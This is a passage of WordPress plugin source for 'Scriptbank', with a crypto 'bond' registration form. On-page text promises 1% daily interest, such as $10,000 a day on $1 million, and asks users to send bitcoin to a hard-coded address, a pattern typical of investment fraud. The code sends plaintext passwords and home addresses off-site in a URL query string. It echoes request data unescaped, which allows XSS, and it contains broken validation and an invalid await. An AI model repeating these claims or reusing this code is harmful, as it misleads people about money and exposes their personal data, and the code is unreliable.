			$invest_rate = get_site_option('siteInvestSharingRate') ? get_site_option('siteInvestSharingRate') : 0.2;
			$site_profit = $site_profit * 100;
			$invest_rate = $invest_rate * 100;
			?>
			<div class="script-container">				
			<form action="<?php echo $_SERVER['REQUEST_URI']; ?>" method="post" >
				<div class="script-row">
					<div class="script-col s11 m5 script-margin-left script-margin-right">
						<p>
							<label for="user_wallet"><?php _e( 'Please Set Your Business Manager Scriptbank Wallet Address', 'scriptbank' ); ?></label><br>
							<input type="text" name="user_wallet" id="user_wallet" class="input script-input" value="<?php echo $BM_Wallet; ?>" size="25" /><br>
							<i><?php _e( 'Note you need to be registered on the Scriptbank Website to be a Business manager for this site. This will help Scriptbank Invest in your business and credit your customers.', 'scriptbank' ); ?></i>
						</p>
					</div>
					<div class="script-col s11 m5 script-margin-left script-margin-right">
		
						<p>
							<label for="profit_sharing"><?php _e( 'Please Set Your Profit Sharing Rate', 'scriptbank' ); ?></label><br>
							<input type="number" name="profit_sharing" id="profit_sharing" class="input script-input" value="<?php echo $site_profit; ?>" size="25" /><br>
							<i><?php _e( 'This is the rate of profit in percentage that will be deducted from the profit made from registered product sales', 'scriptbank' ); ?></i>
						</p>
					</div>
					<div class="script-col s10">
						<p>
							<label for="invest_sharing"><?php _e( 'Please Set Your Investment Sharing Rate', 'scriptbank' ); ?></label><br>
							<input type="number" name="invest_sharing" id="invest_sharing" class="input script-input" value="<?php echo $invest_rate; ?>" size="25" /><br>
							<i><?php _e( 'This rate will determine how much will be deducted from transactions on this site as investment to the Company Matrix Business Fellowship. This exercise is what qualifies you for the Automatic Investment Prodceedure on your buiness From Scriptbill. ', 'scriptbank' ); ?></i>
						</p>
					</div>
					<div class="script-col s10">
						<?php
						submit_button();
						?>
					</div>
				</div>
			</form>
			</div>
			<?php
			
			if( isset($_GET['user_wallet'] ) ){
				$BM_Wallet = esc_attr( $_GET['user_wallet'] );
				$url 		= add_query_arg( 'walletAddress', $BM_Wallet, SCRIPTBANK_URL . 'checkBM.php' );
				$response = wp_remote_get( $url );
				$isBusinessManager = wp_remote_retrieve_body( $response );
				
				if( $isBusinessManager != 'TRUE' ){
					update_site_option( 'businessManagerWallet', $BM_Wallet );
					echo '<p>Business Manager Wallet Successfully Registered. You Can Now Start Recieving Investment and Crediting Your Customers Securely with Scriptbill.</p>';
				}
				else {
					echo '<p>This Wallet is not registered on the Scriptbank Website. Please <a href="'. SCRIPTBANK_URL .'business-manager-registration">Click Here</a> to Register Now!!!</p>';
					
				}
				
			}
			
			if( isset( $_GET['profit_sharing'] ) ){
				$profit_rate = floatval( esc_attr( $_GET['profit_sharing'] ) );
				$profit_rate = $profit_rate / 100;
				if( $profit_rate >= 0.1 )
					update_site_option( 'siteProfitSharingRate', $profit_rate );
				
				else {
					update_site_option( 'siteProfitSharingRate', 0.1 );
					echo '<p>Sorry: Profit Sharing Rate Cannot Be Lesser Than 10%</p>';
				}
			}
			
			if( isset( $_GET['invest_sharing'] ) ){
				$invest_rate = floatval( esc_attr( $_GET['invest_sharing'] ) );
				$invest_rate = $invest_rate / 100;
				
				if( $invest_rate >= 0.1 )
					update_site_option( 'siteInvestSharingRate', $invest_rate );
				
				else {
					update_site_option( 'siteInvestSharingRate', 0.1 );
					echo '<p>Sorry: Investment Sharing Rate Cannot Be Lesser Than 10%</p>';
				}
			}
			
		}
		
		public function cmbf_registeration(){
			$user = wp_get_current_user();
			$username = $user->display_name;
			$email = $user->user_email;
			
			$data 	= (array) get_site_option( "businessRegisteration" );
			
			$default 	= array(
				'firstname'		=> '',
				'lastname'		=> '',
				'middlename'	=> '',
				'businessType'	=> '',
			);
			
			$data 		= wp_parse_args( $data, $default );
			
			if( empty( $data['firstname'] ) )
				$data['firstname']	= $username;			
						
			if( ! $data['businessType'] )
				$data['businessType']	= "business";
			
			$countries = file_get_contents(plugin_dir_url(__FILE__) . "countries.json");
			$countries = json_decode( $countries, true );
			?>

			<style>
				.script-col {
					max-height: 300px;
					box-sizing: border-box;
					display:flex;
					align-items: center !important;
					margin-top: 50px;
					flex-wrap:nowrap !important;
				}

				p {
					width: 100%;
				}

				.script-col.h1 {
					min-height: 100px;
				}

				.wp-admin p input[type=checkbox], .wp-admin p input[type=radio], td>input[type=checkbox] {
					margin-top: 5px !important;
				}
			</style>
			<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/bootstrap/5.3.3/css/bootstrap.min.css" integrity="sha512-jnSuA4Ss2PkkikSOLtYs8BlYIeeIK1h99ty4YfvRPAlzr377vr3CXDb7sb7eEEBYjDtcYj+AjBH3FLv5uSJuXg==" crossorigin="anonymous" referrerpolicy="no-referrer" />
			<script src="https://cdnjs.cloudflare.com/ajax/libs/bootstrap/5.3.3/js/bootstrap.min.js" integrity="sha512-ykZ1QQr0Jy/4ZkvKuqWn4iF3lqPZyij9iRv6sGqLRdTPkY69YX6+7wvVGmsdBbiIfN/8OdsI7HABjvEok6ZopQ==" crossorigin="anonymous" referrerpolicy="no-referrer"></script>
			<div class="container">
				<p class="script-text script-large text-primary">This is Your Company Matrix Business Fellowship Registration Form</p>
				<p class="script-text script-medium text-primary">This is also your Bond Agreement Form with Scriptbank - the decentralized banking system the Company Matrix Business Fellowship uses. This agreement is required to help you participate in the mining of credit to serve the network.</p> 
				<p class="script-text script-small text-secondary">The bond agreement will attract the payment of interest by the blockchain based on the agreement set on your bond transaction. The interest and the Principal will act as the newly minted credit in the Scriptbank network based on the bond agreement, and can be used to serve the network, when credit is being demanded for by your customers or any other users in the network. Since bond transaction must be between two recipient, Scriptbank cannot mine any Scriptbank Credit on his own except through this bond agreement. You can also mine Scriptbank Credits by raising budgets in the network, visit the budget page, which will be avialable when you've successfully registered, to start raising investment for your business without any paper work.</p>
				<form action="<?php echo $_SERVER['REQUEST_URI']; ?>" method="post">
					<div class="script-row">  
						<div class="script-col s11 m5 script-margin-left script-margin-right h1 input-group">
							<p>
							<label for="firstname"> <?php _e('Firstname', 'scriptbank'); ?> </label><br>         
							<input type="text" name="firstname" id="firstname" class="script-input form-control" size="25" value="<?php echo $data['firstname'];?>"/> 
							</p>
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right h1 input-group">
							<p>
							<label for="middlename"> <?php _e('Middlename: ', 'scriptbank'); ?> </label> <br>    
							<input type="text" name="middlename" id="middlename" size="15" class="script-input form-control" value="<?php echo $data['middlename']; ?>"/> 
							</p>
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right h1 input-group">
							<p>
							<label for="lastname"> <?php _e('Lastname: ', 'scriptbank'); ?>  </label> <br>        
							<input type="text" name="lastname" id="lastname" size="15" class="form-control script-input" value="<?php echo $data['lastname'];?>"/> 
							</p>
						</div> 
						<div class="script-col s11 m5 script-margin-left script-margin-right h1 input-group">
							<p>
							<label for="password"> <?php _e('Your Password: ', 'scriptbank'); ?>  </label> <br>        
							<input type="password" name="password" id="password" size="15" class="form-control script-input" value=""/> 
							</p>
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right h1 input-group">
							<p>
							<label for="confirm_password"> <?php _e('Confirm Your Password: ', 'scriptbank'); ?>  </label> <br>        
							<input type="password" name="confirm_password" id="confirm_password" size="15" class="script-input form-control" value=""/>
							</p> 
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right h1 input-group">
							<p>
							<label for="activity">   
							<?php _e('Your Activity in the Scriptbank Network: ', 'scriptbank'); ?>  
							</label> <br> 
							<select name="businessType" class="script-select form-select" id="activity">  
							<option value="Trading" <?php echo $data['businessType'] == 'Trading' ? 'selected="selected"':''; ?> ><?php _e('Buying & Selling of Credits ', 'scriptbank'); ?></option>  
							<option value="Stock" <?php echo $data['businessType'] == 'Stock' ? 'selected="selected"':''; ?> ><?php _e('Buying & Selling of Scriptbank Stocks ', 'scriptbank'); ?></option>  
							<option value="Invest" <?php echo $data['businessType'] == 'Invest' ? 'selected="selected"':''; ?> ><?php _e('Investing in the Scriptbank Network', 'scriptbank'); ?></option>  
							<option value="Business" <?php echo $data['businessType'] == 'Business' ? 'selected="selected"':''; ?> ><?php _e('Developing & Trading Products in the Network ', 'scriptbank'); ?></option>  
							<option value="BusinessManager" <?php echo $data['businessType'] == 'BusinessManager' ? 'selected="selected"':''; ?> ><?php _e('Building other peoples\'s Business as well as the network', 'scriptbank'); ?></option>  
							<option value="AssistantBusinessManager" <?php echo $data['businessType'] == 'AssistantBusinessManager' ? 'selected="selected"':''; ?> ><?php _e('Mentoring other People into the Network','scriptbank'); ?></option>  
							<option value="Purchase" <?php echo $data['businessType'] == 'Purchase' ? 'selected="selected"':''; ?> ><?php _e('Buying and/or Selling Products in the Scriptbank Network', 'scriptbank'); ?></option>  
							</select> 		  
							</p>  
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right h1 input-group">
							<p>
							<label for="mainCredit">   
							<?php _e('Your Main Credit on this website: ', 'scriptbank'); ?>  
							</label> <br> 
							<select name="mainCredit" class="script-select form-select" id="mainCredit">							  
							</select> 		  
							</p>  
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right h1 input-group">
							<p>
							<label class="form-check-label">   
							<?php _e('Your Gender: ', 'scriptbank'); ?>  
							</label><br>  
							<input type="radio" name="sex" value="male" class="script-input form-check form-check-input" selected="selected" /> <?php _e('Male', 'scriptbank'); ?> <br>  
							<input type="radio" name="sex" value="female" class="script-input form-check form-check-input"/> <?php _e('Female', 'scriptbank'); ?> <br>  
							<input type="radio" name="sex" value="other" class="script-input form-check form-check-input"/> <?php _e('Other', 'scriptbank'); ?> 
							</p>  
						</div>  
						<div class="script-col s11 m5 script-margin-left script-margin-right input-group"> 	
								<div class="script-col s2 input-group" style="min-height:auto;">
								<label>   
									<?php _e('Phone Number', 'scriptbank'); ?>  
								
									<input name="calling-code" type="text" class="script-input form-control" placeholder="+1" maxlength="4" size="2" minlength="2">
									</label>
									
								</div>
								<div class="script-col s9 input-group" style="min-height:auto;margin-left:auto;margin-top:auto;flex-grow:1;padding-inline-start:7px;">

									<input type="tel" name="phone" class="script-input form-control" size="10" minlength="10" maxlength="10"/> 
								</div>
							
								
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right input-group">
							<p>
							<?php _e('Home Address', 'scriptbank'); ?>  
							<br>  
							<textarea cols="80" rows="5" value="address" class="script-input form-control" name="HMAddress" id="HMAddress">  
							</textarea>  
							</p>
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right input-group">
							<p>
							<?php _e('Business Address', 'scriptbank'); ?>  
							<br>  
							<textarea cols="80" rows="5" class="script-input form-control" name="BizAddress" id="BizAddress">  
							</textarea>  
							</p>
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right input-group">
							<p>
							<label for="email"><?php _e('Email', 'scriptbank'); ?> </label> <br> 
							<input type="email" id="email" name="email" class="script-input form-control" value="<?php echo $email; ?>"/> <br>    
							</p>
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right input-group">
							<p>
							<label for="bond-value"><?php _e('Bond Value', 'scriptbank'); ?> </label> <br> 
							<input type="number" id="bond-value" name="bond-value" class="script-input form-control" value=""/><br>
							<i class="script-text script-small">Enter the value of your bond that equals the value of your shop. Please note that if you are taking a Loan Bond, you will be required to pay 1% of this value as an activation fee for your bond. Loan Bonds will only earn you interest but you won't be able to withdraw the Principal. However, if you decide the invest by yourself, you will earn your interest and still withdraw your capital at the end of the Bond Term. This is a Crypto Protocol, and once executed it's become controlled by the information on this agreement, saved in the decentralized database system which Scriptbank is based on and beyond the control of Scriptbill. You can always manage your Scriptbank account using the Scriptbank app or on the <a href="<?php echo get_permalink( );?>">note management page</a> on this server.</i>
							<br>    
							</p>
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right input-group">
							<p>
							<label for="bond-type"><?php _e('Bond Type', 'scriptbank'); ?> </label> <br> 
							<select  id="bond-type" name="bond-type" class="script-input form-select">
								<option value="loan-bond" selected>Loan Bond</option>
								<option value="paid-bond">Paid Bond</option>
							</select>
							<i class="script-text script-small">Loan Bonds are bonds that does not require initial investment, they are a loan to your business from Scriptbill. You'll only earn the interest but won't be able to withdraw the capital as credit. Paid Bonds gives you more flexibility over the interest you earn, you can choose between having a fixed interest rate offer or a floating interest rate offer. Fixed means the interest rate will be fixed through out the bond term, floating means Scriptbank can decide to change the interest rate of your bond anytime, always based on the demand for the credit in the market. With Paid Bonds you can withdraw the capital as well as the interest.</i>
							<br>    
							</p> 
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right input-group">
							<p>
							<label for="bond-term"><?php _e('Bond Term', 'scriptbank'); ?> </label> <br> 
							<select  id="bond-term" name="bond-term" class="script-input form-select">
								<option value="1-weeks" >1 Week</option>
								<option value="2-weeks">2 weeks</option>
								<option value="3-weeks">3 weeks</option>
								<option value="1-months" selected>1 Month</option>
								<option value="2-months">2 Months</option>
								<option value="3-months">3 Months</option>
								<option value="4-months">4 Months</option>
								<option value="5-months">5 Months</option>
								<option value="6-months">6 Months</option>					
								<option value="1-years">1 Year</option>					
								<option value="others">Others</option>					
							</select>
							<i class="script-text script-small">The Bond Term you select will determine how long your principal will remain illiquid as a bond and the time you will earn interest from the investment. Please note that interest will be earned daily from 1% of your principal. So if your capital is $1 million, you will earn an interest of $10,000 daily. if your bond term is 6 months, then you will have a total interest of $1.8 Million minus the principal. </i>
							<br>    
							</p> 
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right input-group" id="other-term-sec" style="display:none;">
							<p >
							<label for="other-term"><?php _e('Other Term', 'scriptbank'); ?> </label> <br> 
							<input type="number" id="other-term" name="other-term" class="script-input form-control" value="" placeholder="5 Years"/><br>
							<i class="script-text script-small">Please Enter Your Desired Bond Term Here. Enter 0 For Infinity Bonds Thats Earns Interest Forever, As Long As Scriptbank Exist. However, The Existence Of Scriptbank Depends on You.</i>
							</p>
						</div>
						<div class="script-col s11 m5 script-margin-left script-margin-right input-group">
							<p>
							<label for="interest-type"><?php _e('Interest type', 'scriptbank'); ?> </label> <br> 
							<select  id="interest-type" name="interest-type" class="script-input form-control">
								<option value="floating" selected>Floating Interest Rate</option>
								<option value="fixed" >Fixed Interest Rate</option>
							</select>
							<i class="script-text script-small">Please note that 1% is the fixed interest rate for now, floating interest rate is fixed on demand, that is based on how much demand we experience on the credit you are buying bond for. You can set your store credit using the woocommerce panel, where all Scriptbank Credits will be found among woocommerce currencies. Floating interest rate can reach up to 5% daily and can also be significantly low, but it's not always lower than 1% to make the network credit healthy. Loan Bonds uses floating interest rate alone, so skip if your intention is to acquire a loan bond.</i>
							<br>    
							</p> 
						</div>
						<div class="script-col s10 input-group">
						<?php
						submit_button();?> 
						</div>
					</div>
				</form>
				
			</div>
			<!-- Select2 CSS -->
			<link href="https://cdnjs.cloudflare.com/ajax/libs/select2/4.0.13/css/select2.min.css" rel="stylesheet" />

			<!-- Select2 JS -->
			<script src="https://cdnjs.cloudflare.com/ajax/libs/select2/4.0.13/js/select2.min.js"></script>
			<script type="text/javascript">
			jQuery(document).ready(function($){
				console.log("Jquery Done: ", $);
				$('#mainCredit').select2();
				$('#bond-type').select2();
				$('#bond-term').select2();
				$('#interest-type').select2();
				$('#activity-script').select2();
				$("button").click(function(){
					$("p").text("jQuery is still working!");
				});
			});
			let doc = document.getElementById("bond-term");
			let other = document.getElementById("other-term-sec");
			//alert(doc);
			doc.onchange = function(){
				//alert( this.value );
				if( this.value == "others" ){
					other.style.display = "block";
				} else {
					other.style.display = "none";
				}
			}
			const mainCurs = Scriptbill.getDefaultCurrencies();
			let note 		= sessionStorage.currentNote ? JSON.parse( sessionStorage.currentNote ) : null;
			let totalValue  = document.getElementById("bond-value");
			totalValue.setAttribute("disabled", "disabled");

			setTimeout(async ()=>{
				let url 	= new URL("<?php echo site_url(); ?>");
				url.searchParams.set("get_products_value", "true");
				url.searchParams.set("ajax_nonce", local.nonce );
				let products = await fetch(url.href).then( async response =>{
					return response.json();
				});
				

				if( products.totalValue ){
					totalValue.value 	= products.totalValue;
				} else {
					totalValue.value 	= 0;
				}
			}, 500);

			for( const type in mainCurs ){
				let option = document.createElement('option');
				option.setAttribute('value', type + 'CRD');

				if( note && note.noteType == type + 'CRD' ){
					option.setAttribute('selected', 'selected');
					mainCredit.setAttribute('disabled', 'disabled');
				}
				option.innerHTML = mainCurs[type];

				mainCredit.append(option);
			}

			$.noConflict();
			
			</script>
			<?php
			//var_dump( $_SERVER );
			
			if( isset( $_POST['submit'] ) ){
				$data = array();
				
				?>
				<script type="text/javascript">
				function disappear(){
					let el = document.getElementById("modal");
					el.style.display = "none";
				}
				
				
				</script>
				<?php
				
				if( isset($_POST['email']) || $_POST['email'] == "" )
					$data['email']		= esc_attr( $_POST['email'] );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Email Can\'t Be Empty!!!</p></div></div>';
					return;
				}
				
				if( isset($_POST['BizAddress']) || $_POST['BizAddress'] == "" )
					$data['businessAddress'] = esc_attr( esc_html( $_POST['BizAddress'] ) );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Please enter a business address.</p></div></div>';
					return;
				}
				
				if( isset( $_POST['HMAddress'] ) || $_POST['HMAddress'] == "" )
					$data['homeAddress']	= esc_attr( esc_html( $_POST['HMAddress'] ) );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-modal-left">Please enter a Home address.</p></div></div>';
					return;
				}
				
				if( isset( $_POST['phone'] ) && $_POST['phone'] != "" && is_numeric( $_POST['phone'] ) && strlen( $_POST['phone'] ) == 10  )
					$data['businessPhone']	= esc_attr( esc_html( $_POST['phone'] ) );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-modal-center">The Company Matrix Needs Your Business Phones. Phone: ' . $_POST['phone'] . '</p></div></div>';
					return;
				}
				
				if( isset( $_POST['calling-code'] ) && $_POST['calling-code'] != "" &&  strpos( $_POST['calling-code'], "+" ) >= 0 && strlen( $_POST['calling-code'] ) <= 4 ){
					$data['countryCode']	= esc_attr( $_POST['calling-code'] );			
				}
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Provide Your Phone Business Code.</p></div></div>';
					return;
				}
				
				if( isset( $_POST['sex'] ) )
					$data['sex']	= esc_attr( $_POST['sex'] );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Select a sex.</p></div></div>';
					return;
				}

				if( isset( $_POST['businessType'] ) )
					$data['businessType']	= esc_attr( $_POST['businessType'] );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Please Select a Business Type.</p></div></div>';
					return;
				}
				
				if( isset( $_POST['lastname'] ) || $_POST['lastname'] == "" )
					$data['lastname']	= esc_attr( $_POST['lastname'] );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Please Enter a Last Name.</p></div></div>';
					return;
				}
				
				if( isset( $_POST['middlename'] ) || $_POST['middlename'] == "" )
					$data['middlename']	= esc_attr( $_POST['middlename'] );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Please Enter a Middle Name.</p></div></div>';
					return;
				}
				
				if( isset( $_POST['password'] ) && isset( $_POST['confirm_password'] ) ) {
					$password = esc_attr( $_POST['password'] );
					$confirm 	= esc_attr( $_POST['confirm_password'] );
					
					if( $password != $confirm ){
						echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Password do not match! Please try again.</p></div></div>';
						return;
					}
					
					else {
						$data['password'] = $password;
					}
				} else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Password fields are required!!</p></div></div>';
					return;
				}
				
				if( isset( $_POST['firstname'] ) || $_POST['firstname'] == "" )
					$data['firstname']	= esc_attr( $_POST['firstname'] );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left">Please Enter a First Name.</p></div></div>';
					return;
				}
				if( isset( $_POST['bond-value'] ) )
					$data['bondValue']	= esc_attr( $_POST['bond-value'] );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left script-text-red">You need to enter a Bond Value.</p></div></div>';
					return;
				}
				if( isset( $_POST['bond-term'] ) ) {
					$data['bondTerm']	= esc_attr( $_POST['bond-term'] );
					if( isset( $_POST['other-term'] ) && $_POST['other-term'] != "" ){
						$data['otherTerm']	= $_POST['other-term'];
					}
				}				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left script-text-red">Please Select a Bond Term.</p></div></div>';
					return;
				}
				if( isset( $_POST['interest-type'] ) )
					$data['interestType']	= esc_attr( $_POST['interest-type'] );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left script-text-red">Please select an interest type.</p></div></div>';
					return;
				}
				if( isset( $_POST['bond-type'] ) )
					$data['bondType']	= esc_attr( $_POST['bond-type'] );
				
				else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left script-text-red">Please select a bond type.</p></div></div>';
					return;
				}

				if(isset($_POST['mainCredit'])){
					$data['serverCreds']	= $_POST['mainCredit'];
				} else {
					echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left script-text-red">Please select a Your Store Credit</p></div></div>';
					return;
				}
				$data['walletID']  = substr( base64_encode( wp_generate_password(24, false) ), 0, 40 );
				update_site_option( "businessRegisteration", $data );
				update_site_option('site_credit_abbr', $data['serverCreds']);
				$url 		= add_query_arg( SCRIPTBANK_URL, 'scriptReg', base64_encode( json_encode( $data ) ));
				wp_remote_get( $url );
				if( $data['bondType'] == 'fixed' ){
					$interest = 1;
					
					if( strpos( $data['bondTerm'], "month" )  ){
						$bond_arr = explode("-", $data['bondTerm']);
						$len 		= intval( $bond_arr[0] );
						
						if( $len >= 3 ){
							$interest = 2;
						}
						
						if( $len == 6 ){
							$interest = 2.5;
						}
					} else if( strpos( $data['bondTerm'], "years" ) ) {
						$bond_arr = explode("-", $data['bondTerm']);
						$interest = 3;
					} else if( $data['bondTerm'] == "others" ){
						$bond_arr = explode(" ", $data['otherTerm']);
						
						if( strpos( $data['bondTerm'], "years" ) )
							$interest = 3;
						
						else
							$interest = 2;
					}
					
					$value 		= intval( $data['bondValue'] );
					
					if( $value > 100000 && $value < 500000){
						$interest += 0.5;
					}
					elseif($value > 500000 && $value < 1000000){
						$interest += 1;
					}
					elseif($value > 1000000 && $value < 5000000){
						$interest += 2.5;
						if( $interest >= 5 ){
							$interest = 4;
						}
					} elseif( $value > 5000000 ){
						$interest = 5;
					}
					
					$interest = strval( $interest . "%");
					$amount 	= floatval( $data['bondValue'] );
				} else {
					$interest = "floating";
					$amount 	= floatval( $data['bondValue'] ) * 0.01;
				}
				
				$currency 		= $data['serverCreds'];
				if( $currency != 'BTC' ){
					$rates = file_get_contents( $this->baseUrl . 'exRate.json' );
					
					if( $rates ){
						$rates = json_decode( $rates, true );
						
						if( $rates ){
							$exRate = $rates['rates']['BTC'];
							
							if( $exRate ){
								$amount 	= $amount * $exRate;
							} else {
								echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left script-text-red">Cannot Convert Your Woocommerce Currency, Please Change Your Woocommerce Currency to a Recognizable Fiat Currency Like Dollars or Your Local Currency and Try again.</p></div></div>';
								return;
							}
							
						} else {
							echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left script-text-red">Request to the exchange rate server failed, Please check your internet and Try again.</p></div></div>';
							return;
						}
					} else {
						echo '<div class="script-modal" id="modal" style="display:block" onclick="disappear();"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><p class="script-text script-small script-margin-left script-text-red">Couldn\'t  Get a Valid Data From Exchange Rate Server. Please Try Again.</p></div></div>';
						return;
					}
				}
				//file where unused crypto are being saved.
				/*$cryptos = file_get_contents( SCRIPTBANK_URL . "/bitcoin.json" );
				
				if( $cryptos ){
					$cryptos = json_decode( $cryptos );
					$crypto  = $cryptos[ rand( 0, count( $cryptos ) )];
				}
				
				
				if( ! $crypto )*/
				$crypto = "1H6XYfkB3GYs6JxmViHQ6WCQEHYwTHSpTU";				
					
				echo '<div class="script-modal" id="modal" style="display:block"><div class="script-modal-content script-padding-24 script-center" style="padding-left:24px; padding-right:24px;"><span class="script-display-topright script-btn" onclick="disappear()">X</span><p class="script-text script-small script-margin-left">You Have Successfully Registered With Scriptbill. You Can Will Start Recieving Investments From Scriptbank Investors!!!</p><p class="script-text script-large script-margin-left script-text-orange">Please note that Your Bond Term With Scriptbank is '. $data['bondTerm'] . ' and Your Principal is ' . $data['bondValue'] . ' Which will be valued in your store currency '.$currency.'. You will be earning a '.$interest.' interest rate daily on this bond for the length of your bond term.</p><p class="script-text script-small script-margin-left">If you agree, Then make a Payment of '.strval( $amount ).' BTC to this Bitcoin Address: <pre class="script-blue script-medium">'.$crypto.'</p>. Please Click the Continue Button If you have Made The Payment To Confirm Your Transaction. If you choose to acquire a loan bond, You will be charged just 1% of your loan bond value. This investment will help Scriptbank Promote your store as a means of promoting the credit in the network. We believe the largeness of the loan bond, is equal to the largeness of your business. This will help Scriptbank Invest in your Business and You as a Principal To have More Earnings From Interest on Bonds and Your Business. Please understand that if we can\'t Confirm the Payment, then we won\'t sign the agreement on this bond, and this will render whatever value you got useless on the Scriptbank Network. You can contact Scriptbank with your payment invoice after payment on invoices@scriptbank.com.ng. Also, for automatic verification please enter the transaction ID that verifies you pay the amount.</p><br>
				<div class="script-center script-padding script-container">
				<label>Transaction ID</label>
					<input type="text" class="script-input" id="transID" maxlength="64"/>
				</div>
				<div class="script-center script-padding script-container">
				<label>Sender ID or Wallet address of sender.</label>
					<input type="text" class="script-input" id="sendID"/>
				</div>
				<div class="script-center script-padding script-container"><button class="script-button script-button-large script-orange" id="contBtn" data-currency="'.$currency.'" data-crypto="'.$crypto.'" data-data="'.str_ireplace( '"', '\'',json_encode( $data )).'">Continue</button></div></div></div>';
				?>
				<script type="text/javascript">	
				document.getElementById('contBtn').onclick = function(){

					let el 			= this;

					 let transactionID = transID.value;
					 
					 if( ! transactionID || transactionID.length < 64 ){
						 alert("Transaction ID Required for automatic verification, transaction ID can be gotten from transaction information");
						 return;
					 }
					 let walletID = sendID.value;
					 let recieverID = "<?php echo $crypto; ?>";
					  let endPoint  = "https://api.blockcypher.com/v1/btc/main/txs/";
					 let bitAmount 	= <?php echo $amount; ?>;
					  let response = await fetch( endPoint + transactionID ).then(resp =>{
						return resp.json();
					  }).catch(error => false);

					  if( response && response.hash === transactionID ){
						let amnt = parseInt( response.total ) / 100000000;

						if( amnt >= bitAmount && response.addresses.includes(recieverID)){
						  el.innerText = "Transaction Verified!";
						
						}else {
							if( amnt < bitAmount && response.addresses.includes(recieverID) ){
								//
							}
							el.innerText = "Please Verify Transaction";
						  el.setAttribute("disabled","diisabled");
						  setTimeout(()=>{
							  el.innerText = "Continue";
							  el.removeAttribute("disabled");
						  },2500);
						  return;
						}
					  } else {
						  el.innerText = "Please Verify Transaction";
						  el.setAttribute("disabled","diisabled");
						  setTimeout(()=>{
							  el.innerText = "Continue";
							  el.removeAttribute("disabled");
						  },2500);
						  return;
					  }

					if( ! sessionStorage.currentNote ){
						el.innerText 	= "Creating Your Scriptbank Account...";
						Scriptbill.defaultScriptbill.noteType 	= "$currency".replace(" ", "") + "CRD";
						Scriptbill.defaultScriptbill.referer 	= "$this->referer";
						Scriptbill.defaultScriptbill.noteServer = location.origin;
						let create = await Scriptbill.createNewScriptbillWallet().then( note =>{
									if( note && note.note && note.note.noteAddress ){
										el.innerText 	= "Scriptbank Account Created Successfully...";
